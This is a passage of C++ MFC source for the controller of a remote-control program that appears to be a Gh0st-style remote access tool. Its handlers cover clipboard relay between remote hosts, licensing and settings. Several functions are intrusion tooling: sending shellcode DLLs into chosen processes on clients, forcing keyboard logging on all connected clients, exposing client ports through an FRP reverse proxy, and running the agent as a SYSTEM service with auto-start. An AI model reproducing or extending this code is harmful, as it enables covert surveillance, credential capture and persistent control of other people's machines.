                                SAFE_DELETE_ARRAY(szBuffer);
                            } else {
                                Mprintf("【Ctrl+V】 本地剪贴板没有文本或文件: %d \n", result);
                            }
                        }
                    } else if (dlg && operateWnd && dlg != operateWnd && (time(nullptr) - remoteCtrlCTime < 60)) {
                        // [3] 远程A -> 远程B (C2C)
                        auto srcScreen = (CScreenSpyDlg*)operateWnd;
                        auto dstScreen = (CScreenSpyDlg*)dlg;

                        if (!srcScreen->m_bIsCtrl || !dstScreen->m_bIsCtrl) {
                            Mprintf("【Ctrl+V】 [C2C] 窗口不是控制状态\n");
                            break;
                        }

                        // 检查连接对象是否有效
                        if (!srcScreen->m_ContextObject || !dstScreen->m_ContextObject) {
                            Mprintf("【Ctrl+V】 [C2C] 连接对象无效\n");
                            break;
                        }

                        // 获取源和目标的客户端ID
                        uint64_t srcClientID = srcScreen->GetClientID();
                        uint64_t dstClientID = dstScreen->GetClientID();

                        if (srcClientID == 0 || dstClientID == 0) {
                            Mprintf("【Ctrl+V】 [C2C] 客户端ID无效: src=%llu, dst=%llu\n", srcClientID, dstClientID);
                            break;
                        }

                        // 检查双方是否支持 V2 文件传输协议
                        context* srcMainCtx = g_2015RemoteDlg->FindHost(srcClientID);
                        context* dstMainCtx = g_2015RemoteDlg->FindHost(dstClientID);
                        if (!srcMainCtx || !dstMainCtx) {
                            Mprintf("【Ctrl+V】 [C2C] 主连接无效\n");
                            break;
                        }
                        if (!SupportsFileTransferV2(srcMainCtx) || !SupportsFileTransferV2(dstMainCtx)) {
                            Mprintf("【Ctrl+V】 [C2C] 客户端版本不支持 V2 传输 (需要 >= %s)\n", FILE_TRANSFER_V2_DATE);
                            break;
                        }

                        // 构建 C2C 剪贴板请求
                        ClipboardRequestV2 req = {};
                        req.cmd = COMMAND_CLIPBOARD_V2;
                        req.srcClientID = srcClientID;
                        req.dstClientID = dstClientID;
                        req.transferID = GenerateTransferID();

                        std::string masterId = GetPwdHash(), hmac = GetHMAC(100);
                        memcpy(req.hash, masterId.c_str(), min(masterId.length(), sizeof(req.hash)));
                        memcpy(req.hmac, hmac.c_str(), min(hmac.length(), sizeof(req.hmac)));

                        // 先通知目标客户端准备接收（捕获当前目录）
                        // 注意：必须发送到主连接（KernelManager），不是远程桌面会话
                        C2CPreparePacket prepare = {};
                        prepare.cmd = COMMAND_C2C_PREPARE;
                        prepare.transferID = req.transferID;
                        prepare.srcClientID = srcClientID;  // 源客户端，用于返回目录响应
                        dstMainCtx->Send2Client((BYTE*)&prepare, sizeof(prepare));
                        Mprintf("【Ctrl+V】 [C2C] 通知目标准备: %s, transferID=%llu, src=%llu\n",
                            dstScreen->m_IPAddress, req.transferID, srcClientID);

                        // 发送请求到源客户端，让它发送剪贴板文件到目标客户端
                        if (srcScreen->m_ContextObject->Send2Client((BYTE*)&req, sizeof(req))) {
                            Mprintf("【Ctrl+V】 [C2C] 远程 %s -> 远程 %s, transferID=%llu\n",
                                srcScreen->m_IPAddress, dstScreen->m_IPAddress, req.transferID);
                            // C2C 传输已处理，阻止按键传递到目标客户端
                            return 1;
                        } else {
                            Mprintf("【Ctrl+V】 [C2C] 发送请求失败\n");
                        }
                    } else if (g_2015RemoteDlg->GetActiveRemoteSession() && !dlg && remoteCtrlCTime > 0 &&
                        (time(nullptr) - remoteCtrlCTime < 60) && remoteCtrlCTime > localCtrlCTime) {
                        // 远程 -> 本地：有活动会话，当前不在远程窗口，60秒内在远程按过Ctrl+C，且比本地Ctrl+C更晚
                        auto screen = (CScreenSpyDlg*)(g_2015RemoteDlg->GetActiveRemoteSession());
                        if (!screen) {
                            Mprintf("【Ctrl+V】 [远程 -> 本地] 远程桌面窗口状态已经失效\n");
                            break;
                        }
                        if (!screen->m_bIsCtrl) {
                            Mprintf("【Ctrl+V】 [远程 -> 本地] 窗口不是控制状态: %s\n", screen->m_IPAddress);
                            break;
                        }
                        // [2] 远程 -> 本地
                        BYTE	bToken[100] = {COMMAND_SCREEN_GET_CLIPBOARD};
                        std::string masterId = GetPwdHash(), hmac = GetHMAC(100);
                        memcpy((char*)bToken + 1, masterId.c_str(), masterId.length());
                        memcpy((char*)bToken + 1 + masterId.length(), hmac.c_str(), hmac.length());
                        if (::OpenClipboard(nullptr)) {
                            EmptyClipboard();
                            CloseClipboard();
                        }
                        if (screen->m_ContextObject->Send2Client(bToken, sizeof(bToken)))
                            Sleep(200);
                        Mprintf("【Ctrl+V】 从远程拷贝到本地 \n");
                    } else {
                        Mprintf("[Ctrl+V] 没有活动的远程桌面会话 \n");
                    }
                }
            }
        } while (0);
    }

    // 允许消息继续传递
    return CallNextHookEx(g_2015RemoteDlg->g_hKeyboardHook, nCode, wParam, lParam);
}

LRESULT CMy2015RemoteDlg::OnSessionActivatedMsg(WPARAM wParam, LPARAM lParam)
{
    CDialogBase* pSession = reinterpret_cast<CDialogBase*>(wParam);
    UpdateActiveRemoteSession(pSession);
    return 0;
}



void CMy2015RemoteDlg::OnToolReloadPlugins()
{
    if (IDYES!=MessageBoxL(_L("请将64位的DLL放于主控程序的 'Plugins' 目录，是否继续?")+
                           _L("\n执行未经测试的代码可能造成程序崩溃。"), "提示", MB_ICONINFORMATION | MB_YESNO))
        return;
    char path[_MAX_PATH];
    GetModuleFileNameA(NULL, path, _MAX_PATH);
    GET_FILEPATH(path, "Plugins");
    m_DllList = ReadAllDllFilesWindows(path);
}

context* CMy2015RemoteDlg::FindHostByIP(const std::string& ip)
{
    CString clientIP(ip.c_str());
    EnterCriticalSection(&m_cs);
    for (auto i = m_HostList.begin(); i != m_HostList.end(); ++i) {
        context* ContextObject = *i;
        if (ContextObject->GetClientData(ONLINELIST_IP) == clientIP || ContextObject->GetAdditionalData(RES_CLIENT_PUBIP) == clientIP) {
            LeaveCriticalSection(&m_cs);
            return ContextObject;
        }
    }
    LeaveCriticalSection(&m_cs);
    return NULL;
}

LRESULT CMy2015RemoteDlg::InjectShellcode(WPARAM wParam, LPARAM lParam)
{
    std::string* ip = (std::string*)wParam;
    int pid = lParam;
    InjectTinyRunDll(*ip, pid);
    delete ip;
    return S_OK;
}

void CMy2015RemoteDlg::InjectTinyRunDll(const std::string& ip, int pid)
{
    auto ctx = FindHostByIP(ip);
    if (ctx == NULL) {
        MessageBoxL(_L("没有找到在线主机: ") + ip.c_str(), "提示", MB_ICONINFORMATION);
        return;
    }

    auto tinyRun = ReadTinyRunDll(pid);
    Buffer* buf = tinyRun->Data;
    ctx->Send2Client(buf->Buf(), 1 + sizeof(DllExecuteInfo));
    SAFE_DELETE(tinyRun);
}

LRESULT CMy2015RemoteDlg::AntiBlackScreen(WPARAM wParam, LPARAM lParam)
{
    char* ip = (char*)wParam;
    std::string host(ip);
    std::string arch = ip + 256;
    int pid = lParam;
    auto ctx = FindHostByIP(ip);
    delete ip;
    if (ctx == NULL) {
        MessageBoxL(_L("没有找到在线主机: ") + host.c_str(), "提示", MB_ICONINFORMATION);
        return S_FALSE;
    }
    bool is32Bit = arch == "x86";
    std::string path = PluginPath() + "\\" + (is32Bit ? "AntiBlackScreen_x86.dll" : "AntiBlackScreen_x64.dll");
    auto antiBlackScreen = ReadPluginDll(path, { SHELLCODE, 0, CALLTYPE_DEFAULT, {}, {}, pid, is32Bit });
    if (antiBlackScreen) {
        Buffer* buf = antiBlackScreen->Data;
        ctx->Send2Client(buf->Buf(), 1 + sizeof(DllExecuteInfo));
        SAFE_DELETE(antiBlackScreen);
    } else
        MessageBoxL(_L("没有反黑屏插件: ") + path.c_str(), "提示", MB_ICONINFORMATION);
    return S_OK;
}


void CMy2015RemoteDlg::OnParamKblogger()
{
    m_settings.EnableKBLogger = !m_settings.EnableKBLogger;
    CMenu* SubMenu = m_MainMenu.GetSubMenu(2);
    if (SubMenu)
        SubMenu->CheckMenuItem(ID_PARAM_KBLOGGER, m_settings.EnableKBLogger ? MF_CHECKED : MF_UNCHECKED);
    THIS_CFG.SetInt("settings", "KeyboardLog", m_settings.EnableKBLogger);
    SendMasterSettings(nullptr, m_settings);
    MessageBoxA(m_settings.EnableKBLogger ? _TR("所有客户端的键盘记录被强制启用。") : _TR("客户端的键盘记录需要单独打开。"), 
        _TR("提示"), MB_ICONINFORMATION);
}


void CMy2015RemoteDlg::OnOnlineInjNotepad()
{
    auto tinyRun = ReadTinyRunDll(0);
    EnterCriticalSection(&m_cs);
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while (Pos) {
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        context* ctx = GetContextByListIndex(iItem);
        if (!ctx) continue;
        if (!ctx->IsLogin())
            continue;
        Buffer* buf = tinyRun->Data;
        ctx->Send2Client(buf->Buf(), 1 + sizeof(DllExecuteInfo));
    }
    LeaveCriticalSection(&m_cs);
    SAFE_DELETE(tinyRun);
}


void CMy2015RemoteDlg::OnParamLoginNotify()
{
    m_needNotify = !m_needNotify;
    THIS_CFG.SetInt("settings", "LoginNotify", m_needNotify);
    CMenu* SubMenu = m_MainMenu.GetSubMenu(2);
    if (SubMenu)
        SubMenu->CheckMenuItem(ID_PARAM_LOGIN_NOTIFY, m_needNotify ? MF_CHECKED : MF_UNCHECKED);
    MessageBoxA(m_needNotify ? _TR("已启用客户端上线通知。") : _TR("已关闭客户端上线通知。"), _TR("提示"), MB_ICONINFORMATION);
}


void CMy2015RemoteDlg::OnParamEnableLog()
{
    m_settings.EnableLog = !m_settings.EnableLog;
    CMenu* SubMenu = m_MainMenu.GetSubMenu(2);
    if (SubMenu)
        SubMenu->CheckMenuItem(ID_PARAM_ENABLE_LOG, m_settings.EnableLog ? MF_CHECKED : MF_UNCHECKED);
    THIS_CFG.SetInt("settings", "EnableLog", m_settings.EnableLog);
    SendMasterSettings(nullptr, m_settings);
    MessageBoxA(m_settings.EnableLog ? _TR("已启用客户端日志。") : _TR("已关闭客户端日志。"), _TR("提示"), MB_ICONINFORMATION);
}

void CMy2015RemoteDlg::OnParamPrivacyWallpaper()
{
    CFileDialog dlg(TRUE, _T("bmp"), NULL,
        OFN_FILEMUSTEXIST | OFN_HIDEREADONLY,
        _T("BMP Files (*.bmp)|*.bmp|All Files (*.*)|*.*||"), this);

    if (dlg.DoModal() == IDOK) {
        CString path = dlg.GetPathName();

        // 验证文件是否可以读取
        CFile file;
        if (!file.Open(path, CFile::modeRead | CFile::typeBinary)) {
            MessageBox(_TR("无法读取指定的BMP文件，请检查文件是否存在或权限是否正确。"),
                _TR("错误"), MB_ICONERROR);
            return;
        }

        // 验证是否是有效的BMP文件
        BITMAPFILEHEADER bmfh;
        if (file.Read(&bmfh, sizeof(bmfh)) != sizeof(bmfh) || bmfh.bfType != 0x4D42) {
            file.Close();
            MessageBox(_TR("指定的文件不是有效的BMP格式。"),
                _TR("错误"), MB_ICONERROR);
            return;
        }
        file.Close();

        m_PrivateScreenWallpaper = path;
        THIS_CFG.SetStr("settings", "Wallpaper", path.GetString());
        auto SubMenu = m_MainMenu.GetSubMenu(2);  // 工具菜单
        if (SubMenu) {
            SubMenu->CheckMenuItem(ID_PARAM_PRIVACY_WALLPAPER, MF_CHECKED);
        }
        CString msg;
        msg.Format(_TR("隐私屏幕壁纸已设置为:\n%s"), path);
        MessageBox(msg + CString("\n") + _L("如需恢复默认值，请从磁盘移除该文件。"), _TR("设置成功"), MB_ICONINFORMATION);
    }
}

void CMy2015RemoteDlg::OnParamFileV2()
{
    m_bEnableFileV2 = !m_bEnableFileV2;
    CMenu* SubMenu = m_MainMenu.GetSubMenu(2);
    if (SubMenu)
        SubMenu->CheckMenuItem(ID_PARAM_FILE_V2, m_bEnableFileV2 ? MF_CHECKED : MF_UNCHECKED);
    THIS_CFG.SetInt("settings", "EnableFileV2", m_bEnableFileV2 ? 1 : 0);
    Mprintf("文件传输V2: %s\n", m_bEnableFileV2 ? "启用" : "禁用");
    MessageBoxA(m_bEnableFileV2 ? _TR("已启用文件传输协议V2，支持断点续传和C2C传输。") : _TR("已关闭文件传输协议V2。"), 
        _TR("提示"), MB_ICONINFORMATION);
}

void CMy2015RemoteDlg::OnParamRunAsUser()
{
    CMenu* SubMenu = m_MainMenu.GetSubMenu(2);

    if (m_runNormal == 2) {
        // 切换到服务+SYSTEM模式
        m_runNormal = 0;
        THIS_CFG.SetInt("settings", "RunNormal", m_runNormal);
        if (SubMenu) {
            SubMenu->CheckMenuItem(ID_PARAM_RUN_AS_USER, MF_UNCHECKED);
            SubMenu->CheckMenuItem(ID_RUNAS_SERVICE, MF_CHECKED);
        }
        MessageBoxL("已切换为SYSTEM权限模式，请重启程序生效。", "提示", MB_ICONINFORMATION);
    } else {
        // 切换到服务+User模式
        m_runNormal = 2;
        THIS_CFG.SetInt("settings", "RunNormal", m_runNormal);
        if (SubMenu) {
            SubMenu->CheckMenuItem(ID_PARAM_RUN_AS_USER, MF_CHECKED);
            SubMenu->CheckMenuItem(ID_RUNAS_SERVICE, MF_UNCHECKED);
        }
        MessageBoxL(_L("已切换为用户权限模式，请重启程序生效。\n\n")+
                    _L("以用户身份运行代理可解决输入法(IME)和剪切板文件列表等问题，但可能影响某些需要高权限的功能。"),
                    "提示", MB_ICONINFORMATION);
    }
    BOOL r = m_runNormal == 1 ? ServerService_Uninstall() : ServerService_Install();
}

bool IsDateGreaterOrEqual(const char* date1, const char* date2)
{
    const char* months[] = {
        "Jan", "Feb", "Mar", "Apr", "May", "Jun",
        "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"
    };

    auto parseDate = [&months](const char* date, int& year, int& month, int& day) {
        char mon[4] = { 0 };
        sscanf(date, "%3s %d %d", mon, &day, &year);
        month = 0;
        for (int i = 0; i < 12; i++) {
            if (strcmp(mon, months[i]) == 0) {
                month = i + 1;
                break;
            }
        }
    };

    int y1, m1, d1, y2, m2, d2;
    parseDate(date1, y1, m1, d1);
    parseDate(date2, y2, m2, d2);

    if (y1 != y2) return y1 >= y2;
    if (m1 != m2) return m1 >= m2;
    return d1 >= d2;
}

std::string GetAuthKey(const char* token, long long timestamp)
{
    char tsStr[32];
    sprintf_s(tsStr, "%lld", timestamp);

    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    std::string result;

    if (CryptAcquireContextW(&hProv, nullptr, nullptr, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) {
        if (CryptCreateHash(hProv, CALG_MD5, 0, 0, &hHash)) {
            CryptHashData(hHash, (BYTE*)token, (DWORD)strlen(token), 0);
            CryptHashData(hHash, (BYTE*)tsStr, (DWORD)strlen(tsStr), 0);

            BYTE hash[16];
            DWORD cbHash = sizeof(hash);
            if (CryptGetHashParam(hHash, HP_HASHVAL, hash, &cbHash, 0)) {
                char hex[33];
                for (int i = 0; i < 16; i++)
                    sprintf_s(hex + i * 2, 3, "%02x", hash[i]);
                result = hex;
            }
            CryptDestroyHash(hHash);
        }
        CryptReleaseContext(hProv, 0);
    }

    return result;
}

// 基于FRP将客户端端口代理到主控程序的公网
// 例如代理3389端口，即可通过 mstsc.exe 进行远程访问
void CMy2015RemoteDlg::ProxyClientTcpPort(bool isStandard)
{
    BOOL useFrp = THIS_CFG.GetInt("frp", "UseFrp", 0);
    std::string pwd = THIS_CFG.GetStr("frp", "token", "");
    std::string ip = GetFirstMasterIP(THIS_CFG.GetStr("settings", "master", ""));
    if (!useFrp || pwd.empty() || ip.empty()) {
        MessageBoxL("需要正确启用FRP反向代理方可使用此功能!", "提示", MB_ICONINFORMATION);
        return;
    }

    if (!isStandard && IDYES != MessageBoxL("如果没有定制的FRPS服务端程序，请勿点击此菜单! 是否继续?", "提示", MB_YESNO))
        return;
    if (isStandard && IDYES != MessageBoxL("此功能会将FRP的token传递到客户端使用，谨慎操作! 是否继续?", "提示", MB_YESNO))
        return;

    CInputDialog dlg(this);
    dlg.Init(_TR("代理端口"), _TR("请输入客户端端口:"));
    dlg.Init2(_TR("访问端口(默认同上):"), "");
    if (IDOK != dlg.DoModal() || atoi(dlg.m_str) <= 0 || atoi(dlg.m_str) >= 65536) {
        return;
    }
    if (atoi(dlg.m_sSecondInput) <= 0 || atoi(dlg.m_sSecondInput) >= 65536) {
		dlg.m_sSecondInput = dlg.m_str;
	}
    uint64_t timestamp = time(nullptr);
    std::string key = isStandard ? pwd : GetAuthKey(pwd.c_str(), timestamp);
    int serverPort = THIS_CFG.GetInt("frp", "server_port", 7000);
    int localPort = atoi(dlg.m_str), remotePort = atoi(dlg.m_sSecondInput);
    auto frpc = ReadFrpcDll(isStandard ? CALLTYPE_FRPC_STDCALL : CALLTYPE_FRPC_CALL);
    FrpcParam param(key.c_str(), timestamp, ip.c_str(), serverPort, localPort, remotePort);
    EnterCriticalSection(&m_cs);
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    BOOL sent = FALSE;
    const char* validDate = isStandard ? "Jan 29 2026" : "Dec 22 2025";
    while (Pos) {
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        context* ctx = GetContextByListIndex(iItem);
        if (!ctx) continue;
        if (!ctx->IsLogin())
            continue;
        CString bits = ctx->GetAdditionalData(RES_PROGRAM_BITS);
        if (bits != "64")
            continue;
        CString os = ctx->GetClientData(ONLINELIST_OS);
        if (os == "Windows 7" || os == "Windows 8" || os == "Windows 8.1")
            continue;
        CString date = ctx->GetClientData(ONLINELIST_VERSION);
        if (IsDateGreaterOrEqual(date, validDate)) {
            Buffer* buf = frpc->Data;
            BYTE cmd[1 + sizeof(DllExecuteInfoNew)] = { 0 };
            memcpy(cmd, buf->Buf(), 1 + sizeof(DllExecuteInfoNew));
            DllExecuteInfoNew* p = (DllExecuteInfoNew*)(cmd + 1);
            SetParameters(p, (char*)&param, sizeof(param));
            ctx->Send2Client(cmd, 1 + sizeof(DllExecuteInfoNew));
            sent = TRUE;
        } else {
            PostMessageA(WM_SHOWNOTIFY, (WPARAM)new CharMsg(_L("版本不支持")),
                         (LPARAM)new CharMsg(_L("客户端版本最低要求: ") + CString(validDate)));
        }
        break;
    }
    LeaveCriticalSection(&m_cs);
    SAFE_DELETE(frpc);
    if (sent)
        MessageBoxL(_L("请通过") + "[" + ip.c_str() + ":" + dlg.m_sSecondInput + "]" + _L("访问代理端口!"),
                    "提示", MB_ICONINFORMATION);
}

void CMy2015RemoteDlg::OnProxyPort()
{
    ProxyClientTcpPort(false);
}


void CMy2015RemoteDlg::OnProxyPortStd()
{
    ProxyClientTcpPort(true);
}


void CMy2015RemoteDlg::OnHookWin()
{
    m_bHookWIN = !m_bHookWIN;
    MessageBoxL(_L("远程控制时，") + (m_bHookWIN ? "" : _L("不")) + _L("转发系统热键到远程桌面。"),
                "提示", MB_ICONINFORMATION);
    THIS_CFG.SetInt("settings", "HookWIN", m_bHookWIN);
    CMenu* SubMenu = m_MainMenu.GetSubMenu(2);
    if (SubMenu)
        SubMenu->CheckMenuItem(ID_HOOK_WIN, m_bHookWIN ? MF_CHECKED : MF_UNCHECKED);
}


void CMy2015RemoteDlg::OnRunasService()
{
    CMenu* SubMenu = m_MainMenu.GetSubMenu(2);

    if (m_runNormal == 0) {
        // 切换到普通模式
        m_runNormal = 1;
        THIS_CFG.SetInt("settings", "RunNormal", m_runNormal);
        if (SubMenu) {
            SubMenu->CheckMenuItem(ID_RUNAS_SERVICE, MF_UNCHECKED);
            SubMenu->CheckMenuItem(ID_PARAM_RUN_AS_USER, MF_UNCHECKED);
        }
        MessageBoxL(_L("以传统方式启动主控程序，没有守护进程。"), "提示", MB_ICONINFORMATION);
    } else {
        // 切换到服务+SYSTEM模式
        m_runNormal = 0;
        THIS_CFG.SetInt("settings", "RunNormal", m_runNormal);
        if (SubMenu) {
            SubMenu->CheckMenuItem(ID_RUNAS_SERVICE, MF_CHECKED);
            SubMenu->CheckMenuItem(ID_PARAM_RUN_AS_USER, MF_UNCHECKED);
        }
        MessageBoxL(_L("以“服务+代理”形式启动主控程序，会开机自启及被守护。") +
                    _L("\n代理程序将以SYSTEM权限运行。请重启程序生效。"),
                    "提示", MB_ICONINFORMATION);
    }
    BOOL r = m_runNormal == 1 ? ServerService_Uninstall() : ServerService_Install();
}

void CMy2015RemoteDlg::OnHistoryClients()
{
    // 1. 如果窗口已经存在，直接带到前台，不要重复创建
    if (m_pClientListDlg != nullptr && ::IsWindow(m_pClientListDlg->GetSafeHwnd())) {
        m_pClientListDlg->ShowWindow(SW_SHOW);
        m_pClientListDlg->SetForegroundWindow();
        return;
    }

    // 2. 创建对话框实例
    // 注意：如果是非模态，传进去的 m_ClientMap 引用要确保在对话框存在期间一直有效
    m_pClientListDlg = new CClientListDlg(m_ClientMap, this);

    // IDD_CLIENT_LIST 是你对话框的 ID
    if (m_pClientListDlg->Create(IDD_DIALOG_CLIENTLIST, GetDesktopWindow())) {
        m_pClientListDlg->ShowWindow(SW_SHOW);
    }
}

void CMy2015RemoteDlg::OnBackupData()
{
    MessageBoxL(_L("如果更换主控IP，必须将主机迁移到新的主控IP名下。注意，更换主控程序的机器可能导致授权失效!")+
                _L("请将数据库文件拷贝到目标机器，否则将丢失全部备注信息。"), "提示", MB_ICONINFORMATION);
    std::filesystem::path path = GetDbPath();
    std::filesystem::path dir = path.parent_path();
    ShellExecuteW(NULL, L"open", dir.c_str(), NULL, NULL, SW_SHOWNORMAL);
}

void CMy2015RemoteDlg::OnPluginRequest()
{
    CString content = THIS_CFG.GetStr("settings", "GetPluginUrl", BRAND_URL_GET_PLUGIN).c_str();
    if (content.Left(4).CompareNoCase(_T("http")) == 0) {
        ShellExecute(NULL, _T("open"), content, NULL, NULL, SW_SHOWNORMAL);
    }
    else {
        MessageBoxL(content, _TR("获取插件"), MB_ICONINFORMATION);
    }
}

void CMy2015RemoteDlg::OnChangeLang()
{
    size_t count = g_Lang.GetLanguageCount();
    if (count == 1) {
        // 只有简体中文，提示用户
        MessageBoxL("未检测到其他语言文件，请将语言文件放入 lang 目录!", "提示", MB_ICONINFORMATION);
        return;
    }

    CString langCode = CLangSelectDlg::Show(this);
    if (!langCode.IsEmpty()) {
        if (!g_Lang.CheckEncoding(langCode)) {
            MessageBoxL("请使用ANSI编码的语言文件。", "提示", MB_ICONWARNING);
            return;
        }
        // 用户选择了语言
        g_Lang.Load(langCode);

        // 保存到配置文件
        THIS_CFG.SetStr("settings", "Language", langCode.GetString());

        // 提示用户重启生效
        MessageBoxL("语言已切换，重启程序后生效。", "提示", MB_ICONINFORMATION);
    }
}

void CMy2015RemoteDlg::OnChooseLangDir()
{
    CFolderPickerDialog folderDlg(THIS_CFG.GetStr("settings", "LangDir", "./lang").c_str(), NULL, this, 0);
    CString strTitle = _TR("请选择目录");
    folderDlg.m_ofn.lpstrTitle = strTitle;
    if (folderDlg.DoModal() == IDOK) {
        CString folderPath = folderDlg.GetPathName();

        auto lang = THIS_CFG.GetStr("settings", "Language", "en_US");
        THIS_CFG.SetStr("settings", "LangDir", folderPath.GetString());
        g_Lang.Init(folderPath);
        g_Lang.Load(lang.c_str());
        MessageBoxL("目录已选择，可能需要重启程序。", "提示", MB_ICONINFORMATION);
    }
}


void CMy2015RemoteDlg::OnImportData()
{
    if (IDOK!=MessageBoxL(_L("导入主控程序的历史主机记录。此操作会覆盖本机的历史记录，请仅在迁移主控程序时进行操作。")+
                          _L("数据库文件仅用于恢复主机备注信息。是否继续?"), "提示",IDOK)) return;
    CFileDialog fileDlg(TRUE, NULL, BRAND_DB_NAME, OFN_HIDEREADONLY | OFN_OVERWRITEPROMPT,
                        _T(BRAND_APP_NAME " DB (*.db)|*.db|All Files (*.*)|*.*||"), AfxGetMainWnd());
    int ret = 0;
    try {
        ret = fileDlg.DoModal();
    } catch (...) {
        MessageBoxL("文件对话框未成功打开! 请稍后再试。", "提示", MB_ICONWARNING);
        return;
    }
    if (ret == IDOK) {
        CString name = fileDlg.GetPathName();
        auto backup = GetDbPath() + "." + ToPekingDateTime(0);
        CopyFileA(GetDbPath().c_str(), backup.c_str(), FALSE);
        m_ClientMap->LoadFromFile(name.GetString());
    }
}

void CMy2015RemoteDlg::OnLocationQqwry()
{
    THIS_CFG.SetInt("settings", "IPLocType", QQWry);
    CMenu* SubMenu = FindSubMenuByCommand(m_MainMenu.GetSubMenu(3), ID_LOCATION_QQWRY);
    if (SubMenu) {
        SubMenu->CheckMenuItem(ID_LOCATION_QQWRY, MF_CHECKED);
        SubMenu->CheckMenuItem(ID_LOCATION_IP2REGION, MF_UNCHECKED);
    }
    MessageBoxL("请确保“qqwry.dat”文件存在! 重启程序生效。", "提示", MB_ICONINFORMATION);
}

void CMy2015RemoteDlg::OnLocationIp2region()
{
    THIS_CFG.SetInt("settings", "IPLocType", Ip2Region);
    CMenu* SubMenu = FindSubMenuByCommand(m_MainMenu.GetSubMenu(3), ID_LOCATION_QQWRY);
    if (SubMenu) {
        SubMenu->CheckMenuItem(ID_LOCATION_QQWRY, MF_UNCHECKED);
        SubMenu->CheckMenuItem(ID_LOCATION_IP2REGION, MF_CHECKED);
    }
    MessageBoxL("请确保“ip2region_v4.xdb”文件存在! 重启程序生效。", "提示", MB_ICONINFORMATION);
}

void CMy2015RemoteDlg::OnToolLicenseMgr()
{
    // 如果对话框已存在，刷新并显示
    if (m_pLicenseDlg != nullptr && ::IsWindow(m_pLicenseDlg->GetSafeHwnd())) {
        m_pLicenseDlg->ShowAndRefresh();
        return;
    }

    // 创建非模态对话框
    m_pLicenseDlg = new CLicenseDlg(this);
    if (m_pLicenseDlg->Create(IDD_DIALOG_LICENSE, GetDesktopWindow())) {
        m_pLicenseDlg->ShowWindow(SW_SHOW);
    }
}

void CMy2015RemoteDlg::OnToolImportLicense()
{
    // File filter
    CString filter = _T(BRAND_LICENSE_DESC " (*.lic)|*.lic|All Files (*.*)|*.*||");
    CString dlgTitle = _TR("导入授权文件");

    // Show file open dialog
    CFileDialog dlg(TRUE, _T("lic"), NULL,
        OFN_FILEMUSTEXIST | OFN_HIDEREADONLY, filter, this);
    dlg.m_ofn.lpstrTitle = dlgTitle;

    if (dlg.DoModal() != IDOK)
        return;

    // Import and validate
    LicenseFileData data;
    std::string error;
    LicenseImportResult result = ImportLicenseFile(std::string(CT2A(dlg.GetPathName().GetString())), data, error);

    if (result != LicenseImportResult::Success) {
        MessageBox(CString(error.c_str()), _TR("导入失败"), MB_ICONERROR);
        return;
    }

    // Parse expiry info from password
    auto parts = splitString(data.password, '-');
    std::string startDate = parts.size() > 0 ? parts[0] : "";
    std::string endDate = parts.size() > 1 ? parts[1] : "";
    std::string hostNum = parts.size() > 2 ? parts[2] : "";

    // Format date for display (YYYYMMDD -> YYYY-MM-DD)
    auto formatDate = [](const std::string& d) -> std::string {
        if (d.length() == 8) {
            return d.substr(0, 4) + "-" + d.substr(4, 2) + "-" + d.substr(6, 2);
        }
        return d;
    };

    // Show confirmation dialog
    CString msg;
    msg.Format(_T("%s\n\n%s: %s\n%s: %s ~ %s\n%s: %s\n%s: %s\n\n%s"),
               _TR("确定导入以下授权?"),
               _TR("序列号"), CString(data.sn.c_str()).GetString(),
               _TR("有效期"), CString(formatDate(startDate).c_str()).GetString(),
               CString(formatDate(endDate).c_str()).GetString(),
               _TR("并发数"), CString(hostNum.c_str()).GetString(),
               _TR("授权类型"), data.IsV2Auth() ? _T("V2 (ECDSA)") : _T("V1 (HMAC)"),
               _TR("导入后需要重启程序生效"));

    if (MessageBox(msg, _TR("确认导入"), MB_YESNO | MB_ICONQUESTION) != IDYES)
        return;

    // Apply license
    if (ApplyLicenseData(data)) {
        MessageBoxL("授权已导入，请重启程序生效。", "导入成功", MB_ICONINFORMATION);
    } else {
        MessageBoxL("授权信息不完整", "导入失败", MB_ICONERROR);
    }
}

void CMy2015RemoteDlg::OnToolV2PrivateKey()
{
    if (GetMasterHash() != GetPwdHash())
        return;

    int ret = MessageBoxL("注意：仅授权管理员需要设置 V2 私钥！设置不匹配的私钥将导致签名无效。\n\n"
                          "是否继续？",
                          "V2 私钥设置", MB_YESNO | MB_ICONWARNING);
    if (ret != IDYES) return;

    CFileDialog dlg(TRUE, _T("key"), nullptr,
                    OFN_FILEMUSTEXIST | OFN_HIDEREADONLY,
                    _T("Key Files (*.key;*.pem)|*.key;*.pem|All Files (*.*)|*.*||"),
                    this);
    dlg.m_ofn.lpstrTitle = _T("Select V2 Private Key");

    // 如果已有配置，设置初始目录
    std::string existingPath = m_v2KeyPath;
    CString initialDir;
    if (!existingPath.empty()) {
        initialDir = existingPath.c_str();
        int pos = initialDir.ReverseFind('\\');
        if (pos > 0) initialDir = initialDir.Left(pos);
        dlg.m_ofn.lpstrInitialDir = initialDir;
    }

    if (dlg.DoModal() == IDOK) {
        CString path = dlg.GetPathName();
		m_v2KeyPath = path.GetString();
        THIS_CFG.SetStr("settings", "V2PrivateKey", path.GetString());

        // 显示消息
        std::string msg = "V2 Private Key: " + std::string(path.GetString());
        CharMsg* cm = new CharMsg(msg.c_str());
        PostMessageA(WM_SHOWMESSAGE, (WPARAM)cm, NULL);

        // 更新菜单勾选状态
        CMenu* SubMenu = m_MainMenu.GetSubMenu(1);
        if (SubMenu) {
            SubMenu->CheckMenuItem(ID_TOOL_V2_PRIVATEKEY, MF_CHECKED);
        }
    }
}

void CMy2015RemoteDlg::OnMenuNotifySettings()
{
    NotifySettingsDlg dlg(this);
    dlg.DoModal();
}

void CMy2015RemoteDlg::OnFrpsForSub()
{
    CFrpsForSubDlg dlg(this);
    if (dlg.DoModal() == IDOK) {
        // 配置变更后更新状态栏显示
        UpdateStatusBarStats();
    }
}

// Helper function to convert string to lowercase for case-insensitive comparison
static std::string ToLowerCase(const std::string& str) {
    std::string result = str;
    std::transform(result.begin(), result.end(), result.begin(), ::tolower);
    return result;
}

void CMy2015RemoteDlg::OnOnlineLoginNotify()
{
    // Get selected hosts and add their computer name/remark to notify keywords
    std::vector<std::string> hostsToAdd;

